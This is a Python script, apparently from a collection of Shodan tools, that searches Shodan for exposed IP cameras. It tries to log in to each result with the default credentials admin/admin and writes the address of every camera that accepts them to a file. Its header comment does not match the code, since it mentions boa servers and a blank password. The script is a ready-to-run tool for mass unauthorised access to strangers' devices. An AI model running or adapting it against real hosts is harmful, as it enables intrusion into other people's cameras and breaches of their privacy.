#!/usr/bin/env python
#
# boa.py
# Search SHODAN for boa http with default user admin and pass blank.
#
# Author: random_robbie

import shodan
import json
import requests
import sys
from requests.auth import HTTPBasicAuth
# Configuration
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from common import get_api_key, http_url, open_output

# Optionally hardcode your Shodan API key here, or leave empty to use $SHODAN_API_KEY
API_KEY = ""
API_KEY = get_api_key(API_KEY)
SEARCH_FOR = 'Wireless Day/Night IP Camera'

session = requests.Session()

def check_login (IP,PORT):
	try:
		print ("[*] Testing: "+IP+" on Port: "+PORT+" [*]")
		if PORT == "443":
			url = http_url(IP, PORT, scheme="https")+"/"
		else:
			url = http_url(IP, PORT)+"/"
		headers = {"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Upgrade-Insecure-Requests":"1","User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:54.0) Gecko/20100101 Firefox/54.0","Connection":"close","Accept-Language":"en-US,en;q=0.5","Content-Type":"application/x-www-form-urlencoded"}
		response = session.get(url, headers=headers, verify=False ,timeout=15,auth=HTTPBasicAuth("admin","admin"))
		if response.status_code == 401:
			print ("[*] Default Creds Changed [*]")
		else:
			print ("\n[*] Logged in with default creds [*]\n")
			text_file = open("vun.txt", "a")
			text_file.write(""+IP+":"+PORT+"\n")
			text_file.close()
			
	except requests.exceptions.Timeout:
		print ("[*] "+IP+" Timeout unable to connect [*]")
	except Exception as e:
		print('Error: %s' % e)



	
	
try:
        # Setup the api
		api = shodan.Shodan(API_KEY)

        # Perform the search
		result = api.search(SEARCH_FOR)

        # Loop through the matches and print each IP
		for service in result['matches']:
				IP = str(service['ip_str'])
				PORT = str(service['port'])
				check_login (IP,PORT)

				
except Exception as e:
		print('Error: %s' % e)
		sys.exit(1)